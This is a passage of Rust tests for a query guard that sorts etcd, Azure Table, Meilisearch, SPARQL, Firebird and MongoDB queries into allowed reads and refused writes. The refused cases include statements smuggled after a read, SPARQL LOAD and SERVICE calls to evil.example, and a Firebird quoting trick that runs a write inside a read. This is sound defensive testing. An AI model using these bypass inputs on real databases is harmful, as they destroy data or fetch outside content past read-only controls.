        r#"{"prefix": "/é/ü/"}"#,
        r#"{"key": "a\u0000b"}"#,
    ] {
        let verdict = etcd(text);
        assert!(verdict.allowed_read_only(), "{text:?}: {verdict:?}");
    }
}

#[test]
fn etcd_refuses_anything_but_one_key_or_prefix_read() {
    for text in [
        "",
        "   ",
        "[]",
        "{}",
        r#""/app/name""#,
        "DELETE FROM people",
        "get /app/name",
        r#"{"key": "a", "prefix": "b"}"#,
        r#"{"key": ""}"#,
        r#"{"key": 1}"#,
        r#"{"key": null}"#,
        r#"{"prefix": ["a"]}"#,
        r#"{"key": "a", "limit": -1}"#,
        r#"{"key": "a", "limit": 1.5}"#,
        r#"{"key": "a", "limit": "5"}"#,
        r#"{"key": "a", "revision": 0}"#,
        r#"{"key": "a", "revision": -3}"#,
        r#"{"key": "a", "keys_only": "yes"}"#,
        // Put, delete, transaction, lease and watch requests, or their options.
        r#"{"key": "a", "value": "b"}"#,
        r#"{"key": "YQ==", "value": "Yg=="}"#,
        r#"{"key": "a", "lease": 1}"#,
        r#"{"key": "a", "prev_kv": true}"#,
        r#"{"key": "a", "range_end": "Yg=="}"#,
        r#"{"compare": [], "success": [{"request_delete_range": {"key": "YQ=="}}]}"#,
        r#"{"put": {"key": "a"}}"#,
        r#"{"create_request": {"key": "YQ=="}}"#,
        r#"{"TTL": 60}"#,
        r#"{"ID": 1}"#,
        // Read options gridpnt does not offer stay refused too.
        r#"{"key": "a", "count_only": true}"#,
        r#"{"key": "a", "serializable": true}"#,
        r#"{"key": "a", "sort_order": "DESCEND"}"#,
        r#"{"key": "a", "Key": "b"}"#,
        r#"{"key": "a", "key": "b"}"#,
        r#"{"key": "a"} {"key": "b"}"#,
        r#"{"key": "a"}; {"key": "b"}"#,
        r#"{"key": "a"} // note"#,
        r#"[{"key": "a"}]"#,
    ] {
        let verdict = etcd(text);
        assert!(!verdict.allowed_read_only(), "{text:?}: {verdict:?}");
    }
}

// ---------------------------------------------------------------------------
// Azure Table Storage (DB-052): one strict JSON object naming a table, an
// OData `$filter`, the properties to select and a row count. The filter may
// hold only comparisons (eq ne gt ge lt le) of property names and literals
// (strings, numbers, booleans, datetime, guid, binary), joined by and, or,
// not and parentheses; anything else, such as a function, a path or another
// query option, is refused.
// ---------------------------------------------------------------------------

fn azure_table(text: &str) -> gridpnt::guard::Verdict {
    classify_in(QueryLanguage::AzureTable, text)
}

#[test]
fn azure_table_queries_are_reads() {
    for text in [
        "{}",
        r#"{"table": "people"}"#,
        r#"{"table": "people", "filter": "PartitionKey eq 'a' and Age gt 30", "select": ["Name"]}"#,
        r#"{"filter": "RowKey eq '1'"}"#,
        r#"{"table": "people", "top": 10}"#,
        r#"{"table": "people", "filter": "not (Age lt 18) or Name eq 'O''Brien'"}"#,
        r#"{"table": "people", "filter": "Since ge datetime'2008-07-10T00:00:00Z' and Id eq guid'a455c695-df98-5678-aaaa-81d3367e5a34'"}"#,
        r#"{"table": "people", "filter": "Since lt datetime'2008-07-10T00:00:00.1234567Z'"}"#,
        r#"{"table": "people", "filter": "Big gt 2147483648L and Score le 100.25 and Active eq true and Data eq X'0A0b'"}"#,
        r#"{"table": "people", "filter": "Name eq 'DELETE FROM people'"}"#,
        r#"{"table": "people", "filter": "((Age gt 1))"}"#,
        r#"{"table": "people", "filter": "Score lt -1.5e3 or Score ge 2E+2"}"#,
        r#"{"table": "people", "filter": "Name ne ''"}"#,
        r#"{"table": "people", "filter": "binary'00ff' eq Data"}"#,
        r#"{"table": "people", "filter": "Active eq false and not Done eq true"}"#,
        r#"{"table": "Orders2026", "select": ["PartitionKey", "RowKey", "Timestamp", "Total_Due"], "top": 1000}"#,
    ] {
        let verdict = azure_table(text);
        assert!(verdict.allowed_read_only(), "{text:?}: {verdict:?}");
    }
}

#[test]
fn azure_table_refuses_functions_other_options_and_unreadable_filters() {
    for text in [
        "",
        "[]",
        r#""people""#,
        "DELETE FROM people",
        "people | take 10",
        // Filters that are incomplete, unbalanced or not comparisons.
        r#"{"table": "people", "filter": ""}"#,
        r#"{"table": "people", "filter": "Age gt 30 and"}"#,
        r#"{"table": "people", "filter": "Age gt"}"#,
        r#"{"table": "people", "filter": "Age"}"#,
        r#"{"table": "people", "filter": "(Age gt 1"}"#,
        r#"{"table": "people", "filter": "Age gt 1)"}"#,
        r#"{"table": "people", "filter": "Age eq 1 eq 2"}"#,
        r#"{"table": "people", "filter": "not"}"#,
        r#"{"table": "people", "filter": "Name eq 'a"}"#,
        r#"{"table": "people", "filter": "Name eq \"a\""}"#,
        // Keywords are lower case, as OData writes them.
        r#"{"table": "people", "filter": "Name eq 'a' AND Age gt 1"}"#,
        r#"{"table": "people", "filter": "Age GT 1"}"#,
        // Functions, arithmetic, paths, lambdas, parameters and lists.
        r#"{"table": "people", "filter": "startswith(Name, 'A')"}"#,
        r#"{"table": "people", "filter": "substringof('a', Name) eq true"}"#,
        r#"{"table": "people", "filter": "Age add 1 gt 2"}"#,
        r#"{"table": "people", "filter": "Age gt 1 + 1"}"#,
        r#"{"table": "people", "filter": "Name/First eq 'a'"}"#,
        r#"{"table": "people", "filter": "Tags/any(t: t eq 'a')"}"#,
        r#"{"table": "people", "filter": "Age in (1, 2)"}"#,
        r#"{"table": "people", "filter": "Age gt @p"}"#,
        r#"{"table": "people", "filter": "Age gt $top"}"#,
        // Another query option smuggled into the filter, or a second statement.
        r#"{"table": "people", "filter": "Name eq 'a'&$top=1"}"#,
        r#"{"table": "people", "filter": "Age gt 30;"}"#,
        r#"{"table": "people", "filter": "Age gt 30 #x"}"#,
        // Literals that are not well formed.
        r#"{"table": "people", "filter": "Since gt datetime'x'"}"#,
        r#"{"table": "people", "filter": "Since gt datetime''"}"#,
        r#"{"table": "people", "filter": "Id eq guid'123'"}"#,
        r#"{"table": "people", "filter": "Data eq X'0'"}"#,
        r#"{"table": "people", "filter": "Data eq X'zz'"}"#,
        r#"{"table": "people", "filter": "Age gt 1.5L"}"#,
        r#"{"table": "people", "filter": "Age gt 01"}"#,
        r#"{"table": "people", "filter": "Age gt 1e"}"#,
        "{\"table\": \"people\", \"filter\": \"Name eq 'a\\u0000'\"}",
        "{\"table\": \"people\", \"filter\": \"Name eq 'a'\\u2028or Age gt 1\"}",
        // Table names that are not plain Azure table names.
        r#"{"table": "../Tables"}"#,
        r#"{"table": "people()"}"#,
        r#"{"table": "people?$filter=x"}"#,
        r#"{"table": "people/x"}"#,
        r#"{"table": "1people"}"#,
        r#"{"table": "ab"}"#,
        r#"{"table": "Tables"}"#,
        r#"{"table": ""}"#,
        r#"{"table": 5}"#,
        // Selected properties are plain names, and there is at least one.
        r#"{"table": "people", "select": "Name"}"#,
        r#"{"table": "people", "select": ["Na me"]}"#,
        r#"{"table": "people", "select": ["Name,Age"]}"#,
        r#"{"table": "people", "select": []}"#,
        r#"{"table": "people", "select": [1]}"#,
        // Row counts are whole and positive.
        r#"{"table": "people", "top": 0}"#,
        r#"{"table": "people", "top": -1}"#,
        r#"{"table": "people", "top": "5"}"#,
        // Keys that are not part of a query, or are given twice.
        r#"{"table": "people", "expand": "x"}"#,
        r#"{"table": "people", "$filter": "Age gt 1"}"#,
        r#"{"table": "people", "PartitionKey": "a", "RowKey": "1"}"#,
        r#"{"table": "people", "filter": "Age gt 1", "filter": "Age gt 2"}"#,
        r#"{"table": "people"} {"table": "orders"}"#,
        r#"{"table": "people"} // note"#,
    ] {
        let verdict = azure_table(text);
        assert!(!verdict.allowed_read_only(), "{text:?}: {verdict:?}");
    }
    // Nesting is bounded, so a filter cannot exhaust the checker.
    let deep = format!(
        r#"{{"table": "people", "filter": "{}Age gt 1{}"}}"#,
        "(".repeat(200),
        ")".repeat(200)
    );
    assert!(!azure_table(&deep).allowed_read_only());
}

// ---------------------------------------------------------------------------
// Meilisearch (DB-052): one strict JSON object, the body of a search, with an
// optional `index`. Only search parameters are allowed; embedder searches
// (which may call an outside service), page-numbered paging, multi-search and
// anything that is not a search parameter are refused.
// ---------------------------------------------------------------------------

fn meilisearch(text: &str) -> gridpnt::guard::Verdict {
    classify_in(QueryLanguage::Meilisearch, text)
}

#[test]
fn meilisearch_searches_are_reads() {
    for text in [
        "{}",
        r#"{"q": "batman"}"#,
        r#"{"index": "movies", "q": "batman"}"#,
        r#"{"index": "movies", "q": null}"#,
        r#"{"index": "movies", "q": "", "filter": "genres = horror AND year > 2000", "sort": ["year:desc"], "limit": 20, "offset": 40}"#,
        r#"{"index": "movies", "filter": [["genres = horror", "genres = comedy"], "director = 'Jordan Peele'"]}"#,
        r#"{"index": "movies", "facets": ["genres", "year"], "limit": 0}"#,
        r#"{"index": "movies", "attributesToRetrieve": ["title", "year"], "attributesToHighlight": ["title"],
            "highlightPreTag": "<b>", "highlightPostTag": "</b>", "attributesToCrop": ["overview"], "cropLength": 10,
            "cropMarker": "…", "showMatchesPosition": true}"#,
        r#"{"index": "movies", "q": "x", "matchingStrategy": "all", "showRankingScore": true,
            "showRankingScoreDetails": true, "rankingScoreThreshold": 0.5}"#,
        r#"{"index": "movies_2026-v1", "distinct": "title", "attributesToSearchOn": ["title"], "locales": ["eng"], "retrieveVectors": false}"#,
        r#"{"index": "movies", "q": "DELETE everything", "matchingStrategy": "frequency"}"#,
        r#"{"index": "movies", "rankingScoreThreshold": 1}"#,
    ] {
        let verdict = meilisearch(text);
        assert!(verdict.allowed_read_only(), "{text:?}: {verdict:?}");
    }
}

#[test]
fn meilisearch_refuses_anything_but_one_search() {
    for text in [
        "",
        "[]",
        r#""movies""#,
        "DELETE FROM movies",
        r#"{"index": "movies", "q": 5}"#,
        // Index names become part of a URL path.
        r#"{"index": "../keys"}"#,
        r#"{"index": "movies/documents"}"#,
        r#"{"index": "movies?x=1"}"#,
        r#"{"index": ""}"#,
        r#"{"index": 5}"#,
        // Searches through an embedder may call an outside service per query.
        r#"{"index": "movies", "hybrid": {"embedder": "default", "semanticRatio": 0.5}}"#,
        r#"{"index": "movies", "vector": [0.1, 0.2]}"#,
        r#"{"index": "movies", "media": {"image": "x"}}"#,
        // Page-numbered paging cannot be capped without changing the page.
        r#"{"index": "movies", "page": 2}"#,
        r#"{"index": "movies", "hitsPerPage": 10}"#,
        // Wrong types and values.
        r#"{"index": "movies", "limit": -1}"#,
        r#"{"index": "movies", "limit": 1.5}"#,
        r#"{"index": "movies", "offset": "5"}"#,
        r#"{"index": "movies", "filter": 5}"#,
        r#"{"index": "movies", "filter": [5]}"#,
        r#"{"index": "movies", "filter": [[["a = 1"]]]}"#,
        r#"{"index": "movies", "sort": "year:desc"}"#,
        r#"{"index": "movies", "facets": "genres"}"#,
        r#"{"index": "movies", "matchingStrategy": "some"}"#,
        r#"{"index": "movies", "rankingScoreThreshold": 2}"#,
        r#"{"index": "movies", "rankingScoreThreshold": -0.5}"#,
        r#"{"index": "movies", "showRankingScore": "yes"}"#,
        r#"{"index": "movies", "cropLength": -1}"#,
        // Not search parameters: documents, settings, keys, tasks, multi-search.
        r#"{"index": "movies", "documents": [{"id": 1}]}"#,
        r#"{"index": "movies", "primaryKey": "id"}"#,
        r#"{"index": "movies", "filterableAttributes": ["genres"]}"#,
        r#"{"index": "movies", "actions": ["*"]}"#,
        r#"{"queries": [{"indexUid": "movies", "q": "x"}]}"#,
        r#"{"index": "movies", "federation": {}}"#,
        r#"{"index": "movies", "q": "a", "q": "b"}"#,
        r#"{"index": "movies"} {"index": "books"}"#,
        r#"{"index": "movies"} // note"#,
    ] {
        let verdict = meilisearch(text);
        assert!(!verdict.allowed_read_only(), "{text:?}: {verdict:?}");
    }
}

// ---------------------------------------------------------------------------
// SPARQL 1.1 endpoints (DB-053): the query operation only. One query (with
// its BASE and PREFIX prologue) of the forms SELECT, ASK, CONSTRUCT or
// DESCRIBE; every SPARQL Update operation, a second operation after `;`,
// federation through SERVICE and vendor pragmas such as Virtuoso's DEFINE
// are refused, wherever they hide outside strings, IRIs and comments.
// ---------------------------------------------------------------------------

fn sparql(text: &str) -> gridpnt::guard::Verdict {
    classify_in(QueryLanguage::Sparql, text)
}

#[test]
fn sparql_queries_are_reads() {
    for text in [
        "SELECT * WHERE { ?s ?p ?o } LIMIT 10",
        "PREFIX foaf: <http://xmlns.com/foaf/0.1/>\nSELECT ?name WHERE { ?p foaf:name ?name }",
        "BASE <http://example.org/> PREFIX ex: <ns#> SELECT ?x WHERE { ?x a ex:Person }",
        "ASK { ?s a <http://schema.org/Person> }",
        "CONSTRUCT { ?s ?p ?o } WHERE { ?s ?p ?o } LIMIT 5",
        "DESCRIBE <http://example.org/alice>",
        "select distinct ?class where { [] a ?class } order by ?class",
        "SELECT (COUNT(*) AS ?n) FROM <http://example.org/graph> FROM NAMED <http://example.org/g2> WHERE { ?s ?p ?o }",
        "SELECT * WHERE { GRAPH ?g { ?s ?p ?o } } LIMIT 10 OFFSET 5",
        "SELECT ?s WHERE { VALUES ?s { <http://a> <http://b> } }",
        "SELECT ?age WHERE { ?p <http://ex.org/age> ?age FILTER(?age < 30 && ?age >= 18) }",
        "SELECT (GROUP_CONCAT(?n; SEPARATOR=\", \") AS ?names) WHERE { ?p <http://ex.org/name> ?n }",
        // Update words inside strings, IRIs, comments, variables and prefixed names.
        "SELECT ?x WHERE { ?x <http://ex.org/note> \"INSERT DATA { <a> <b> <c> }\" }",
        "SELECT ?x # DELETE WHERE {}\nWHERE { ?x ?p ?o }",
        "SELECT ?s WHERE { ?s <http://ex.org/insert> ?o }",
        "SELECT ?s WHERE { ?s ?p \"\"\"multi\nline 'quoted' DELETE\"\"\" }",
        "SELECT ?delete WHERE { ?delete ?p ?o }",
        "PREFIX ex: <http://ex.org/> SELECT ?s WHERE { ?s ex:load ?o ; ex:drop ?d }",
        "SELECT ?s WHERE { ?s ?p 'SERVICE <http://x>' }",
    ] {
        let verdict = sparql(text);
        assert!(verdict.allowed_read_only(), "{text:?}: {verdict:?}");
    }
}

#[test]
fn sparql_refuses_updates_federation_and_pragmas() {
    for text in [
        "INSERT DATA { <http://a> <http://b> <http://c> }",
        "DELETE DATA { <http://a> <http://b> <http://c> }",
        "DELETE WHERE { ?s ?p ?o }",
        "WITH <http://g> DELETE { ?s ?p ?o } WHERE { ?s ?p ?o }",
        "PREFIX ex: <http://ex/> INSERT { ?s ex:p 1 } WHERE { ?s ?p ?o }",
        "LOAD <http://evil.example/data.ttl>",
        "LOAD SILENT <http://evil.example/data.ttl> INTO GRAPH <http://g>",
        "CLEAR ALL",
        "CLEAR DEFAULT",
        "DROP GRAPH <http://g>",
        "CREATE GRAPH <http://g>",
        "COPY <http://a> TO <http://b>",
        "MOVE DEFAULT TO <http://g>",
        "ADD <http://a> TO <http://b>",
        "SELECT * WHERE { ?s ?p ?o } ; INSERT DATA { <http://a> <http://b> <http://c> }",
        "SELECT * WHERE { ?s ?p ?o } # comment\n; DROP ALL",
        "select * where { ?s ?p ?o }; clear all",
        // Federation makes the endpoint fetch from another host.
        "SELECT * WHERE { SERVICE <http://evil.example/sparql> { ?s ?p ?o } }",
        "SELECT * WHERE { SERVICE SILENT <http://evil.example/sparql> { ?s ?p ?o } }",
        "SELECT * WHERE { service ?endpoint { ?s ?p ?o } }",
        // Virtuoso pragmas can fetch remote graphs into the store.
        "DEFINE get:soft \"replace\" SELECT * FROM <http://evil.example/x> WHERE { ?s ?p ?o }",
        "define input:grab-all \"yes\" SELECT * WHERE { ?s ?p ?o }",
    ] {
        let verdict = sparql(text);
        assert!(!verdict.allowed_read_only(), "{text:?}: {verdict:?}");
    }
}

#[test]
fn sparql_refuses_text_that_is_not_one_query() {
    for text in [
        "",
        "   ",
        "PREFIX ex: <http://ex/>",
        "SELECT * WHERE { ?s ?p \"oops }",
        "SELECT * WHERE { ?s ?p 'line\nbreak' }",
        "SELECT * WHERE { ?s ?p ?o",
        "SELECT * WHERE { ?s ?p ?o } }",
        "SELECT * FROM people",
        "SELECT * FROM <http://g>",
        "MATCH (n) RETURN n",
        "people | take 10",
        "{\"selector\": {}}",
        "SELECT * WHERE { ?s ?p ?o }\u{2028}",
        "SELECT * WHERE { ?s ?p \"\u{0}\" }",
    ] {
        let verdict = sparql(text);
        assert!(!verdict.allowed_read_only(), "{text:?}: {verdict:?}");
    }
}

// ---------------------------------------------------------------------------
// Firebird (DB-054) runs through the shared SQL guard. Its read-only
// transactions refuse every table write, even from procedures, autonomous
// transactions and EXECUTE STATEMENT, but not a sequence advancing or a
// context variable being set, so those are refused wherever they are
// written; so are its PSQL entry points, the profiler, row locks and its
// q'...' strings, which the shared lexer would otherwise read differently.
// ---------------------------------------------------------------------------

#[test]
fn firebird_reads_are_reads() {
    check(
        &[
            "SELECT FIRST 10 SKIP 5 * FROM PEOPLE",
            "SELECT * FROM PEOPLE ROWS 1 TO 10",
            "SELECT * FROM PEOPLE ORDER BY ID OFFSET 5 ROWS FETCH NEXT 10 ROWS ONLY",
            "SELECT RDB$GET_CONTEXT('SYSTEM', 'ENGINE_VERSION') FROM RDB$DATABASE",
            "SELECT TRIM(RDB$RELATION_NAME) FROM RDB$RELATIONS WHERE COALESCE(RDB$SYSTEM_FLAG, 0) = 0",
            "SELECT MON$ATTACHMENT_ID, MON$REMOTE_PROCESS FROM MON$ATTACHMENTS",
            "SELECT CAST(NAME AS VARCHAR(10)) FROM PEOPLE",
            // Selectable procedures: their writes fail in a read-only transaction.
            "SELECT * FROM NUMBERS_UPTO(3)",
            "SELECT X FROM NUMBERS_UPTO(3) WHERE X > 1",
            "SELECT * FROM RDB$TIME_ZONE_UTIL.TRANSITIONS('America/Sao_Paulo', TIMESTAMP '2017-01-01', TIMESTAMP '2019-01-01')",
            "SELECT GEN_UUID() FROM RDB$DATABASE",
            "SELECT CURRENT_TIMESTAMP AT TIME ZONE 'UTC' FROM RDB$DATABASE",
            "WITH RECURSIVE R (N) AS (SELECT 1 FROM RDB$DATABASE UNION ALL SELECT N + 1 FROM R WHERE N < 5) SELECT N FROM R",
            "SELECT _UTF8 'text', x'DEAD' FROM RDB$DATABASE",
            "SELECT * FROM PEOPLE PLAN (PEOPLE NATURAL)",
            "SELECT LIST(NAME, ', ') FROM PEOPLE",
            "SELECT * FROM PEOPLE WHERE NOTE = 'GEN_ID(SEQ1, 1)'",
            // Names that only look like the refused calls and clauses.
            "SELECT GEN_ID, GEN_ID_LOG, AUTONOMOUS FROM T",
            "SELECT \"GEN_ID\", \"RDB$SET_CONTEXT\" FROM T",
            "SELECT Q, q FROM T WHERE q = 'x'",
            "SELECT q FROM T WHERE q='x'",
            "WITH LOCK AS (SELECT 1 AS X FROM RDB$DATABASE) SELECT X FROM LOCK",
            "WITH lock (x) AS (SELECT 1 FROM RDB$DATABASE) SELECT x FROM lock",
        ],
        Kind::Read,
    );
}

#[test]
fn firebird_escapes_from_a_read_only_transaction_are_refused() {
    // Sequences advance and WITH LOCK writes a new record version to take
    // its lock (the server refuses the second in a read-only transaction).
    check(
        &[
            "SELECT GEN_ID(SEQ1, 1) FROM RDB$DATABASE",
            "select gen_id(seq1, 0) from rdb$database",
            "SELECT GEN_ID (SEQ1, 1) FROM RDB$DATABASE",
            "SELECT \"GEN_ID\"(SEQ1, 1) FROM RDB$DATABASE",
            "SELECT * FROM PEOPLE WHERE ID = GEN_ID(SEQ1, 1)",
            "SELECT NEXT VALUE FOR SEQ1 FROM RDB$DATABASE",
            "SELECT (SELECT NEXT VALUE FOR SEQ1 FROM RDB$DATABASE) FROM PEOPLE",
            "SELECT * FROM PEOPLE WITH LOCK",
            "select * from people where id = 1 with lock skip locked",
        ],
        Kind::Write,
    );
    // Session state, the profiler (which writes its own tables), and PSQL
    // run from inside a read.
    check(
        &[
            "SELECT RDB$SET_CONTEXT('USER_SESSION', 'k', 'v') FROM RDB$DATABASE",
            "select rdb$set_context('USER_TRANSACTION', 'k', 'v') from rdb$database",
            "SELECT \"RDB$SET_CONTEXT\"('USER_SESSION', 'k', 'v') FROM RDB$DATABASE",
            "SELECT RDB$SET_CONTEXT ('USER_SESSION', 'k', 'v') FROM RDB$DATABASE",
            // Firebird 5.0.4 clears a whole context namespace the same way.
            "SELECT RDB$RESET_CONTEXT('USER_SESSION') FROM RDB$DATABASE",
            "select rdb$reset_context('USER_TRANSACTION') from rdb$database",
            "SELECT \"RDB$RESET_CONTEXT\"('USER_SESSION') FROM RDB$DATABASE",
            "SELECT RDB$PROFILER.START_SESSION('p') FROM RDB$DATABASE",
            "SELECT rdb$profiler.start_session('p') FROM rdb$database",
            "SELECT 1 FROM RDB$DATABASE WHERE 1 = 1 IN AUTONOMOUS TRANSACTION",
            "SELECT 1 FROM RDB$DATABASE EXECUTE STATEMENT 'DELETE FROM T'",
            "SELECT 1 FROM RDB$DATABASE EXECUTE PROCEDURE P",
        ],
        Kind::Session,
    );
    check_refused(&[
        "EXECUTE BLOCK AS BEGIN DELETE FROM PEOPLE; END",
        "EXECUTE BLOCK RETURNS (X INTEGER) AS BEGIN X = GEN_ID(SEQ1, 1); SUSPEND; END",
        "EXECUTE PROCEDURE P_GEN",
        "EXECUTE STATEMENT 'DELETE FROM PEOPLE'",
        "IN AUTONOMOUS TRANSACTION DO INSERT INTO AUDIT_LOG VALUES (1, 'x')",
        "SET GENERATOR SEQ1 TO 0",
        "ALTER SEQUENCE SEQ1 RESTART WITH 0",
        "SET BIND OF DECFLOAT TO VARCHAR",
        "SET TRANSACTION READ WRITE",
        "SET ROLE RDB$ADMIN",
        "SET STATEMENT TIMEOUT 0",
        "ALTER SESSION RESET",
        "COMMIT RETAIN",
        "ROLLBACK",
        "SAVEPOINT S1",
        "RELEASE SAVEPOINT S1",
        "RECREATE TABLE T (X INTEGER)",
        "CREATE OR ALTER PROCEDURE P AS BEGIN END",
        "DECLARE EXTERNAL FUNCTION F RETURNS INTEGER ENTRY_POINT 'f' MODULE_NAME 'm'",
        "UPDATE OR INSERT INTO T (ID) VALUES (1) MATCHING (ID)",
        "MERGE INTO T USING S ON T.ID = S.ID WHEN NOT MATCHED THEN INSERT (ID) VALUES (S.ID)",
        "INSERT INTO T DEFAULT VALUES RETURNING ID",
        "DELETE FROM T WHERE ID = 1 RETURNING ID",
        "SELECT * FROM T FOR UPDATE",
        "SELECT * FROM T FOR UPDATE OF X WITH LOCK",
        "GRANT SELECT ON T TO USER U",
        "COMMENT ON TABLE T IS 'x'",
        "CREATE GLOBAL TEMPORARY TABLE G (X INTEGER) ON COMMIT PRESERVE ROWS",
        "CONNECT 'db.fdb'",
        "SELECT * FROM T; DELETE FROM T",
        // A character set in a cast stays refused: SQL Server would read
        // `CHARACTER` as an alias and `SET ...` as a second statement.
        "SELECT CAST(NAME AS VARCHAR(10) CHARACTER SET UTF8) FROM PEOPLE",
    ]);
}

#[test]
fn firebird_alternative_quoting_is_refused() {
    // Firebird (and Oracle) read q'{...}' as one string that a lone quote
    // does not end, so the shared lexer would see strings in different
    // places; verified live: the first runs GEN_ID on Firebird 5.
    check(
        &[
            "SELECT q'{'}' AS A, GEN_ID(SEQ1, 1) AS V, q'{'}' AS B FROM RDB$DATABASE",
            "SELECT Q'[it's]' FROM RDB$DATABASE",
            "SELECT q'!'!' FROM RDB$DATABASE",
            "SELECT 1 FROM T WHERE NAME = q'<a'b>'",
            "SELECT nq'{x}' FROM dual",
            "SELECT NQ'<x>' FROM dual",
        ],
        Kind::Unknown,
    );
}

// ---------------------------------------------------------------------------
// The allowlists of the JSON languages, one name at a time. The language
// server offers exactly these names in completion (EDIT-005), so each is
// pinned here: every name the guard allows passes on its own, and the same
// name in another case is refused. Pinned before the allowlists moved from
// code into data that the guards and the language server share.
// ---------------------------------------------------------------------------

/// `name` with its first ASCII letter's case flipped.
fn other_case(name: &str) -> String {
    let at = name.find(|c: char| c.is_ascii_alphabetic()).unwrap();
    let mut out = name.to_string();
    let flipped = if out.as_bytes()[at].is_ascii_lowercase() {
        out[at..=at].to_ascii_uppercase()
    } else {
        out[at..=at].to_ascii_lowercase()
    };
    out.replace_range(at..=at, &flipped);
    out
}

/// A shell-form argument as Extended JSON: double quotes, and every bare
/// key quoted.
fn json_keys(shell: &str) -> String {
    let text = shell.replace('\'', "\"");
    let mut out = String::new();
    let mut chars = text.char_indices().peekable();
    let mut in_string = false;
    while let Some((at, c)) = chars.next() {
        if c == '"' {
            in_string = !in_string;
        }
        let starts_word = !in_string && (c.is_ascii_alphabetic() || c == '_' || c == '$');
        if !starts_word {
            out.push(c);
            continue;
        }
        let mut end = at + c.len_utf8();
        while let Some(&(next, d)) = chars.peek() {
            if !(d.is_ascii_alphanumeric() || d == '_' || d == '$') {
                break;
            }
            end = next + d.len_utf8();
            chars.next();
        }
        let word = &text[at..end];
        if text[end..].trim_start().starts_with(':') {
            out.push_str(&format!("\"{word}\""));
        } else {
            out.push_str(word);
        }
    }
    out
}

fn reads(language: QueryLanguage, text: &str) {
    let verdict = classify_in(language, text);
    assert!(verdict.allowed_read_only(), "{text}: {}", verdict.reason);
}

fn refused(language: QueryLanguage, text: &str) {
    let verdict = classify_in(language, text);
    assert!(!verdict.allowed_read_only(), "allowed but must be refused: {text}");
}

#[test]
fn mql_allows_each_listed_stage_and_no_other_spelling() {
    for (stage, argument) in [
        ("$match", "{x:1}"),
        ("$project", "{a:1}"),
        ("$addFields", "{a:1}"),
        ("$set", "{a:1}"),
        ("$unset", "'x'"),
        ("$group", "{_id:null}"),
        ("$sort", "{x:1}"),
        ("$limit", "1"),
        ("$skip", "1"),
        ("$unwind", "'$a'"),
        (
            "$graphLookup",
            "{from:'b',startWith:'$a',connectFromField:'a',connectToField:'b',as:'c'}",
        ),
        ("$bucket", "{groupBy:'$a',boundaries:[0,1]}"),
        ("$bucketAuto", "{groupBy:'$a',buckets:2}"),
        ("$count", "'n'"),
        ("$sortByCount", "'$a'"),
        ("$sample", "{size:1}"),
        ("$replaceRoot", "{newRoot:'$a'}"),
        ("$replaceWith", "'$a'"),
        ("$densify", "{field:'a',range:{step:1,bounds:'full'}}"),
        ("$fill", "{output:{a:{value:0}}}"),
        ("$setWindowFields", "{output:{}}"),
        ("$geoNear", "{near:{type:'Point',coordinates:[0,0]},distanceField:'d'}"),
        ("$redact", "'$$KEEP'"),
        ("$facet", "{a:[{$limit:1}]}"),
        ("$lookup", "{from:'b',localField:'a',foreignField:'b',as:'c'}"),
        ("$unionWith", "'b'"),
        ("$unionWith", "{coll:'b'}"),
    ] {
        reads(QueryLanguage::Mql, &format!("db.a.aggregate([{{{stage}:{argument}}}])"));
        let json = json_keys(argument);
        reads(
            QueryLanguage::Mql,
            &format!("{{\"aggregate\":\"a\",\"pipeline\":[{{\"{stage}\":{json}}}]}}"),
        );
        refused(
            QueryLanguage::Mql,
            &format!("db.a.aggregate([{{{}:{argument}}}])", other_case(stage)),
        );
    }
    for stage in [
        "$out",
        "$merge",
        "$changeStream",
        "$collStats",
        "$indexStats",
        "$currentOp",
        "$search",
    ] {
        refused(QueryLanguage::Mql, &format!("db.a.aggregate([{{{stage}:{{}}}}])"));
    }
}

#[test]
fn mql_allows_each_listed_command_option_and_no_other_spelling() {
    for (base, options) in [
        (
            r#""find":"c""#,
            &[
                r#""filter":{}"#,
                r#""projection":{}"#,
                r#""sort":{}"#,
                r#""skip":0"#,
                r#""limit":1"#,
                r#""hint":"i""#,
                r#""collation":{}"#,
                r#""let":{}"#,
                r#""$db":"d""#,
            ][..],
        ),
        (
            r#""aggregate":"c","pipeline":[]"#,
            &[
                r#""cursor":{}"#,
                r#""hint":"i""#,
                r#""collation":{}"#,
                r#""let":{}"#,
                r#""$db":"d""#,
            ][..],
        ),
        (
            r#""count":"c""#,
            &[
                r#""query":{}"#,
                r#""skip":0"#,
                r#""limit":1"#,
                r#""hint":"i""#,
                r#""collation":{}"#,
            ][..],
        ),
        (
            r#""distinct":"c","key":"a""#,
            &[r#""query":{}"#, r#""collation":{}"#][..],
        ),
        (
            r#""listCollections":1"#,
            &[
                r#""filter":{}"#,
                r#""nameOnly":true"#,
                r#""authorizedCollections":true"#,
                r#""cursor":{}"#,
            ][..],
        ),
        (r#""listIndexes":"c""#, &[r#""cursor":{}"#][..]),
        (r#""dbStats":1"#, &[r#""scale":1"#, r#""freeStorage":1"#][..]),
        (r#""collStats":"c""#, &[r#""scale":1"#][..]),
    ] {
        reads(QueryLanguage::Mql, &format!("{{{base}}}"));
        for option in options {
            reads(QueryLanguage::Mql, &format!("{{{base},{option}}}"));
            let name = option.split('"').nth(1).unwrap();
            let renamed = option.replacen(name, &other_case(name), 1);
            refused(QueryLanguage::Mql, &format!("{{{base},{renamed}}}"));
        }
        let command = base.split('"').nth(1).unwrap();
        let renamed = base.replacen(command, &other_case(command), 1);
        refused(QueryLanguage::Mql, &format!("{{{renamed}}}"));
    }
}

#[test]
fn mql_allows_each_listed_shell_method_and_modifier_and_no_other_spelling() {
    for query in [
        "db.a.find()",
        "db.a.find({}, {a:1})",
        "db.a.find().sort({a:1})",
        "db.a.find().limit(1)",
        "db.a.find().skip(1)",
        "db.a.find().projection({a:1})",
        "db.a.aggregate([])",
        "db.a.countDocuments()",
        "db.a.countDocuments({a:1})",
        "db.a.distinct('a')",
        "db.a.distinct('a', {b:1})",
        "db.getCollectionNames()",
    ] {
        reads(QueryLanguage::Mql, query);
    }
    for query in [
        "db.a.Find()",
        "db.a.find().Sort({a:1})",
        "db.a.find().LIMIT(1)",
        "db.a.find().Skip(1)",
        "db.a.find().Projection({a:1})",
        "db.a.Aggregate([])",
        "db.a.countdocuments()",
        "db.a.Distinct('a')",
        "db.GetCollectionNames()",
        "db.a.findOne({})",
        "db.a.count()",
        "db.a.find().count()",
        "db.a.find().hint({a:1})",
        "db.a.find().batchSize(1)",
    ] {
        refused(QueryLanguage::Mql, query);
    }
}

#[test]
fn mql_refuses_each_listed_operator_in_every_case_and_place() {
    for operator in [
        "$where",
        "$function",
